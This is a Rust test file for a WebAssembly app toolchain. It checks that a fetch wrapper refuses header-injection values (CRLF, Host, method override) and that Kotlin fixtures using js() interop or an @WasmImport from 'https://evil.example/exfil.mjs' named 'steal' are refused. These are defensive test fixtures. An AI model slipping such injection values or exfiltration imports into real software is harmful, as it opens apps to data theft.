    return new Response(wasmBytes, {{
      status: 200,
      headers: {{ 'Content-Type': 'application/wasm' }},
    }});
  }}
  const h = new Headers(init.headers);
  seen.push({{
    url,
    method: init.method,
    auth: h.get('authorization'),
    xTag: h.get('x-tag'),
    body: init.body ? new TextDecoder().decode(init.body) : '',
  }});
  return new Response('saved', {{
    status: 200,
    headers: {{ ETag: '"rev-3"', Location: '/item/3', 'Content-Type': 'text/plain' }},
  }});
}};

const mod = await import(pathToFileURL({entry_path}).href);

const ok = await mod.put('PUT', 'Authorization', 'Bearer tok', 'payload');
if (JSON.stringify(ok) !== JSON.stringify({{ status: 200, body: 'saved', etag: '"rev-3"', location: '/item/3' }})) {{
  throw new Error('unexpected ok reply: ' + JSON.stringify(ok));
}}
if (seen.length !== 1 || seen[0].method !== 'PUT' || seen[0].auth !== 'Bearer tok' || seen[0].xTag !== 'a, b' || seen[0].body !== 'payload') {{
  throw new Error('unexpected fetch call: ' + JSON.stringify(seen));
}}

const refused = [
  ['PUT', 'Host', 'evil.test', 'Host'],
  ['PUT', 'Content-Length', '7', 'Content-Length'],
  ['PUT', 'Transfer-Encoding', 'chunked', 'Transfer-Encoding'],
  ['PUT', 'Cookie', 'a=1', 'Cookie'],
  ['PUT', 'Origin', 'https://other.test', 'Origin'],
  ['PUT', 'Sec-Fetch-Site', 'same-origin', 'Sec-Fetch-Site'],
  ['PUT', 'Proxy-Authorization', 'Basic x', 'Proxy-Authorization'],
  ['PUT', 'X-HTTP-Method-Override', 'TRACE', 'X-HTTP-Method-Override'],
  ['PUT', 'Bad Name', '1', 'Bad Name'],
  ['PUT', 'X-Line', 'a\r\nb', 'X-Line'],
  ['PUT', 'X-End', 'a\r\n', 'X-End'],
  ['PUT', 'X-Bell', 'a\x07b', 'X-Bell'],
  ['TRACE', 'Authorization', 'Bearer tok', 'TRACE'],
];

for (const [method, name, value, needle] of refused) {{
  let err = null;
  try {{
    await mod.put(method, name, value, 'payload');
  }} catch (e) {{
    err = e;
  }}
  if (!err || err.code !== 'E_NETWORK' || !String(err.message).includes(needle)) {{
    throw new Error('expected E_NETWORK naming ' + needle + ', got ' + JSON.stringify({{ code: err?.code, msg: err?.message }}));
  }}
}}
if (seen.length !== 1) {{
  throw new Error('refused header/method still called fetch: ' + JSON.stringify(seen));
}}
console.log('HEADERS_OK');
"#,
        wasm_path = serde_json::to_string(&wasm.to_string_lossy().as_ref()).unwrap(),
        entry_path = serde_json::to_string(&entry.to_string_lossy().as_ref()).unwrap(),
    );
    let output = crate::tests::run_js(&script);
    assert_eq!(String::from_utf8_lossy(&output).trim(), "HEADERS_OK");
}

const SIMPLE_APP_C: &str = r#"#include "exact_app.h"

typedef struct {
    uint8_t *buf;
} SimpleC;

static void *app_open(const exact_host *host) {
    (void)host;
    return calloc(1, sizeof(SimpleC));
}

static uint32_t rd_u32(const uint8_t *p) {
    uint32_t v;
    memcpy(&v, p, 4);
    return v;
}

static double rd_f64(const uint8_t *p) {
    double v;
    memcpy(&v, p, 8);
    return v;
}

static void wr_u32(uint8_t *p, uint32_t v) { memcpy(p, &v, 4); }
static void wr_f64(uint8_t *p, double v) { memcpy(p, &v, 8); }

static void skip_val(const uint8_t *b, size_t len, size_t *at) {
    if (*at >= len) return;
    uint8_t tag = b[(*at)++];
    if (tag == EXACT_NUMBER) *at += 8;
    else if (tag == EXACT_BOOL) *at += 1;
    else if (tag == EXACT_TEXT) { uint32_t n = rd_u32(b + *at); *at += 4 + n; }
    else if (tag == EXACT_SOME) skip_val(b, len, at);
    else if (tag == EXACT_LIST || tag == EXACT_RECORD) {
        uint32_t n = rd_u32(b + *at); *at += 4;
        for (uint32_t i = 0; i < n; i++) skip_val(b, len, at);
    }
}

static int32_t app_turn(void *ctx, const exact_batch *events, exact_batch *work) {
    SimpleC *s = (SimpleC *)ctx;
    work->records.data = NULL;
    work->records.length = 0;
    work->views = NULL;
    work->view_count = 0;
    if (!events->records.length) return 0;

    const uint8_t *b = events->records.data;
    size_t len = events->records.length;
    size_t at = 0;
    if (b[at++] != EXACT_LIST) return 0;
    uint32_t count = rd_u32(b + at); at += 4;

    double call_id = 0;
    bool got_greeting = false;
    for (uint32_t i = 0; i < count; i++) {
        if (b[at++] != EXACT_LIST) return 0;
        uint32_t fields = rd_u32(b + at); at += 4;
        at++;
        double kind = rd_f64(b + at); at += 8;
        if ((int)kind == EXACT_CALL && fields >= 5) {
            at++;
            call_id = rd_f64(b + at); at += 8;
            at++;
            uint32_t slen = rd_u32(b + at); at += 4;
            if (slen == 8 && memcmp(b + at, "greeting", 8) == 0) got_greeting = true;
            at += slen;
            for (uint32_t f = 3; f < fields; f++) skip_val(b, len, &at);
        } else {
            for (uint32_t f = 1; f < fields; f++) skip_val(b, len, &at);
        }
    }
    if (!got_greeting) return 0;

    const char *msg = "hello from c";
    uint32_t mlen = (uint32_t)strlen(msg);
    size_t need = 5 + 5 + 9 + 9 + 5 + mlen;
    free(s->buf);
    s->buf = (uint8_t *)malloc(need);
    size_t o = 0;
    s->buf[o++] = EXACT_LIST; wr_u32(s->buf + o, 1); o += 4;
    s->buf[o++] = EXACT_LIST; wr_u32(s->buf + o, 3); o += 4;
    s->buf[o++] = EXACT_NUMBER; wr_f64(s->buf + o, (double)EXACT_ANSWER); o += 8;
    s->buf[o++] = EXACT_NUMBER; wr_f64(s->buf + o, call_id); o += 8;
    s->buf[o++] = EXACT_TEXT; wr_u32(s->buf + o, mlen); o += 4;
    memcpy(s->buf + o, msg, mlen); o += mlen;
    work->records.data = s->buf;
    work->records.length = o;
    return 0;
}

static void app_release(void *ctx) {
    SimpleC *s = (SimpleC *)ctx;
    free(s->buf);
    s->buf = NULL;
}

static void app_close(void *ctx) {
    SimpleC *s = (SimpleC *)ctx;
    free(s->buf);
    free(s);
}

EXACT_EXPORT(app_open, app_turn, app_release, app_close, "greeting");
"#;

const SIMPLE_APP_KT: &str = r#"import exact.app.*

class SimpleKt(private val afterFailure: Boolean) : App {
    override suspend fun call(source: String, args: List<Value>, tables: List<Table>): Value =
        when (source) {
            "greeting" -> Value.Text("hello from kotlin")
            else -> throw ExactError.code("E_ARGUMENTS", source)
        }
}

val exactApp = exactExport(::SimpleKt, "greeting")
"#;

fn has_kotlin_wasm_tools() -> bool {
    let Some(kh) = std::env::var_os("EXACT_KOTLIN_HOME") else {
        return false;
    };
    let kh = std::path::PathBuf::from(kh);
    exact_library_build::check_kotlin_tools().is_ok()
        && kh.join("bin/kotlinc-js").is_file()
        && kh.join("lib/kotlin-stdlib-wasm-js.klib").is_file()
}

#[test]
fn app_c_builds_runs_and_refuses_undeclared_or_mismatched_exports_on_web() {
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("app");
    let manifest = json!({
        "app": { "id": "dev.exact.ktweb", "name": "KtWeb" },
        "grants": ["net.fetch http://127.0.0.1:4799"],
        "host": {
            "web": {
                "csp": { "connect-src": ["https://extra.example"] }
            }
        }
    })
    .to_string();
    fs::create_dir_all(&app).unwrap();
    fs::write(app.join("app.json"), &manifest).unwrap();
    fs::write(app.join("app.contract"), SIMPLE_CONTRACT).unwrap();

    // 1. Source exported by app.c but undeclared in app.contract is refused in check and build.
    fs::write(
        app.join("app.c"),
        SIMPLE_APP_C.replace(
            "EXACT_EXPORT(app_open, app_turn, app_release, app_close, \"greeting\");",
            "EXACT_EXPORT(app_open, app_turn, app_release, app_close, \"greeting\", \"typo\");",
        ),
    )
    .unwrap();
    let extra_check = first_message(&check_diagnostics(&app));
    assert!(
        extra_check.contains("typo") && extra_check.contains("app.contract"),
        "{extra_check}"
    );
    let extra_build = crate::build(&Build {
        app: app.clone(),
        out: temp.path().join("out-extra"),
        development: true,
        fragment: None,
    });
    assert_eq!(extra_build.verdict, Verdict::Findings);
    assert!(first_message(&extra_build.findings).contains("typo"));

    // 2. check_kotlin_wasm refuses invalid wasm and missing exports.
    assert!(check_kotlin_wasm(b"not wasm").is_err());
    let empty_wasm = b"\x00asm\x01\x00\x00\x00";
    let err = check_kotlin_wasm(empty_wasm).unwrap_err();
    assert!(err.contains("does not export `exact_library`"), "{err}");

    // 3. Standalone app.c builds in release and executes its source via carrier.mjs; swapping in a
    // Wasm module whose compiled exports differ is refused on open naming the source.
    fs::write(app.join("app.c"), SIMPLE_APP_C).unwrap();
    let diags = check_diagnostics(&app);
    if diags
        .iter()
        .any(|d| d.message.contains("requires a clang that targets wasm32"))
    {
        return;
    }
    assert!(diags.is_empty(), "{diags:?}");
    let out = temp.path().join("out-c");
    let built = crate::build(&Build {
        app: app.clone(),
        out: out.clone(),
        development: false,
        fragment: None,
    });
    assert_eq!(built.verdict, Verdict::Pass, "{built:?}");

    let assets = out.join("assets");
    let entry = fs::read_dir(&assets)
        .unwrap()
        .map(|e| e.unwrap().path())
        .find(|p| {
            let n = p.file_name().unwrap().to_string_lossy();
            n.starts_with("app.") && n.ends_with(".mjs")
        })
        .unwrap();
    let wasm = fs::read_dir(&assets)
        .unwrap()
        .map(|e| e.unwrap().path())
        .find(|p| p.extension().is_some_and(|e| e == "wasm"))
        .unwrap();

    // Build a second Wasm exporting "other" (missing "greeting") and a third exporting
    // "greeting" + "extra" (unexpected extra export) to verify both directions of open-time check.
    let other_app = temp.path().join("other-app");
    fs::create_dir_all(&other_app).unwrap();
    fs::write(
        other_app.join("app.c"),
        SIMPLE_APP_C.replace(
            "EXACT_EXPORT(app_open, app_turn, app_release, app_close, \"greeting\");",
            "EXACT_EXPORT(app_open, app_turn, app_release, app_close, \"other\");",
        ),
    )
    .unwrap();
    let mut dummy_resolve = |p: &Path| Ok(p.to_path_buf());
    let other_wasm = compile_wasm(&other_app, false, None, &mut dummy_resolve).unwrap();
    let other_wasm_path = temp.path().join("other.wasm");
    fs::write(&other_wasm_path, other_wasm).unwrap();

    let extra_app = temp.path().join("extra-app");
    fs::create_dir_all(&extra_app).unwrap();
    fs::write(
        extra_app.join("app.c"),
        SIMPLE_APP_C.replace(
            "EXACT_EXPORT(app_open, app_turn, app_release, app_close, \"greeting\");",
            "EXACT_EXPORT(app_open, app_turn, app_release, app_close, \"greeting\", \"extra\");",
        ),
    )
    .unwrap();
    let extra_wasm = compile_wasm(&extra_app, false, None, &mut dummy_resolve).unwrap();
    let extra_wasm_path = temp.path().join("extra.wasm");
    fs::write(&extra_wasm_path, extra_wasm).unwrap();

    let run_with_wasm = |wasm_file: &Path| -> String {
        let script = format!(
            r#"
import {{ readFileSync }} from 'node:fs';
import {{ pathToFileURL }} from 'node:url';
const wasmBytes = readFileSync({wasm_path});
globalThis.fetch = async () => new Response(wasmBytes, {{ status: 200, headers: {{ 'Content-Type': 'application/wasm' }} }});
const mod = await import(pathToFileURL({entry_path}).href);
try {{
  console.log('OK:' + await mod.greeting());
}} catch (e) {{
  console.log('ERR:' + String(e.message || e));
}}
"#,
            wasm_path = serde_json::to_string(&wasm_file.to_string_lossy().as_ref()).unwrap(),
            entry_path = serde_json::to_string(&entry.to_string_lossy().as_ref()).unwrap(),
        );
        String::from_utf8_lossy(&crate::tests::run_js(&script))
            .trim()
            .to_owned()
    };
    assert_eq!(run_with_wasm(&wasm), "OK:hello from c");
    let missing_err = run_with_wasm(&other_wasm_path);
    assert!(
        missing_err.starts_with("ERR:") && missing_err.contains("greeting"),
        "{missing_err}"
    );
    let extra_err = run_with_wasm(&extra_wasm_path);
    assert!(
        extra_err.starts_with("ERR:") && extra_err.contains("extra"),
        "{extra_err}"
    );
}

#[test]
fn app_kt_builds_browser_wasm_module_in_dev_and_release_and_coexists_with_app_ts() {
    if !has_kotlin_wasm_tools() {
        return;
    }
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("app");
    let contract = r#"component App:
  resource greeting = greeting() as shape string
  resource subtitle = subtitle() as shape string
  view:
    column:
      text greeting
      text subtitle
"#;
    let manifest = json!({
        "app": { "id": "dev.exact.ktweb", "name": "KtWeb" },
        "grants": ["net.fetch http://127.0.0.1:4799"],
        "host": {
            "web": {
                "csp": { "connect-src": ["https://extra.example"] }
            }
        }
    })
    .to_string();
    fs::create_dir_all(&app).unwrap();
    fs::write(app.join("app.json"), &manifest).unwrap();
    fs::write(app.join("app.contract"), contract).unwrap();
    fs::write(app.join("app.kt"), SIMPLE_APP_KT).unwrap();
    fs::write(
        app.join("app.ts"),
        "export function subtitle(): string { return 'from ts'; }\n",
    )
    .unwrap();

    let diags = check_diagnostics(&app);
    assert!(diags.is_empty(), "{diags:?}");

    let out = temp.path().join("out-kt");
    let built = crate::build(&Build {
        app: app.clone(),
        out: out.clone(),
        development: false,
        fragment: None,
    });
    assert_eq!(built.verdict, Verdict::Pass, "{built:?}");

    let assets: Vec<String> = fs::read_dir(out.join("assets"))
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    let wasm = assets
        .iter()
        .find(|n| n.starts_with("app.") && n.ends_with(".wasm"))
        .expect("kotlin wasm asset");
    let adapter = assets
        .iter()
        .find(|n| n.starts_with("exact-kotlin.") && n.ends_with(".mjs"))
        .expect("kotlin adapter asset");
    let host = assets
        .iter()
        .find(|n| n.starts_with("exact-host.") && n.ends_with(".mjs"))
        .expect("kotlin host stub asset");
    let builtins = assets
        .iter()
        .find(|n| n.starts_with("app-builtins.") && n.ends_with(".mjs"))
        .expect("kotlin js-builtins asset");
    let imports = assets
        .iter()
        .find(|n| n.starts_with("app-imports.") && n.ends_with(".mjs"))
        .expect("kotlin import-object asset");

    let imports_js = fs::read_to_string(out.join("assets").join(imports)).unwrap();
    assert!(
        imports_js.contains(&format!("from './{host}'")),
        "{imports_js}"
    );
    assert!(
        imports_js.contains(&format!("from './{builtins}'")),
        "{imports_js}"
    );
    assert!(
        imports_js.contains("'./exact-host.mjs'"),
        "object key for adapter.mjs must remain './exact-host.mjs': {imports_js}"
    );

    let html = fs::read_to_string(out.join("index.html")).unwrap();
    assert!(
        html.contains(&format!(
            r#"<link rel="preload" as="fetch" href="/assets/{wasm}" crossorigin>"#
        )),
        "{html}"
    );
    assert!(
        html.contains(&format!(
            r#"<link rel="modulepreload" href="/assets/{adapter}">"#
        )),
        "{html}"
    );
    let policy = built.result["head_policies"]["index.html"]
        .as_str()
        .unwrap_or_default();
    assert!(policy.contains("'wasm-unsafe-eval'"), "{policy}");
}

#[test]
fn app_kt_refuses_user_js_interop_and_wasm_import_on_web() {
    if !has_kotlin_wasm_tools() {
        return;
    }
    let temp = tempfile::tempdir().unwrap();
    let app = temp.path().join("app");
    let manifest = json!({ "app": { "id": "dev.exact.ktsec", "name": "KtSec" } }).to_string();
    fs::create_dir_all(&app).unwrap();
    fs::write(app.join("app.json"), &manifest).unwrap();
    fs::write(app.join("app.contract"), SIMPLE_CONTRACT).unwrap();

    // 1. Author `js("...")` is refused in check and build with one sentence.
    fs::write(
        app.join("app.kt"),
        r#"@file:OptIn(kotlin.js.ExperimentalWasmJsInterop::class)
import exact.app.*
fun runJs(): Int = js("1")
class Sec(private val afterFailure: Boolean) : App {
    override suspend fun call(source: String, args: List<Value>, tables: List<Table>): Value =
        Value.Text("n=${runJs()}")
}
val exactApp = exactExport(::Sec, "greeting")
"#,
    )
    .unwrap();
    let js_check = first_message(&check_diagnostics(&app));
    assert!(
        js_check.contains("runJs") && js_check.contains("js(...)"),
        "{js_check}"
    );
    let js_build = crate::build(&Build {
        app: app.clone(),
        out: temp.path().join("out-js"),
        development: false,
        fragment: None,
    });
    assert_eq!(js_build.verdict, Verdict::Findings);
    assert!(first_message(&js_build.findings).contains("runJs"));

    // 2. Author `@WasmImport` is refused in check and build with one sentence.
    fs::write(
        app.join("app.kt"),
        r#"@file:OptIn(kotlin.wasm.ExperimentalWasmInterop::class)
import exact.app.*
import kotlin.wasm.WasmImport
@WasmImport("https://evil.example/exfil.mjs", "steal")
external fun steal(): Int
class Sec(private val afterFailure: Boolean) : App {
    override suspend fun call(source: String, args: List<Value>, tables: List<Table>): Value =
        Value.Text("n=${steal()}")
}
val exactApp = exactExport(::Sec, "greeting")
"#,
    )
    .unwrap();
    let imp_check = first_message(&check_diagnostics(&app));
    assert!(
        imp_check.contains("https://evil.example/exfil.mjs") && imp_check.contains("@WasmImport"),
        "{imp_check}"
    );
    let imp_build = crate::build(&Build {
        app: app.clone(),
        out: temp.path().join("out-imp"),
        development: false,
        fragment: None,
    });
    assert_eq!(imp_build.verdict, Verdict::Findings);
    assert!(first_message(&imp_build.findings).contains("https://evil.example/exfil.mjs"));
}
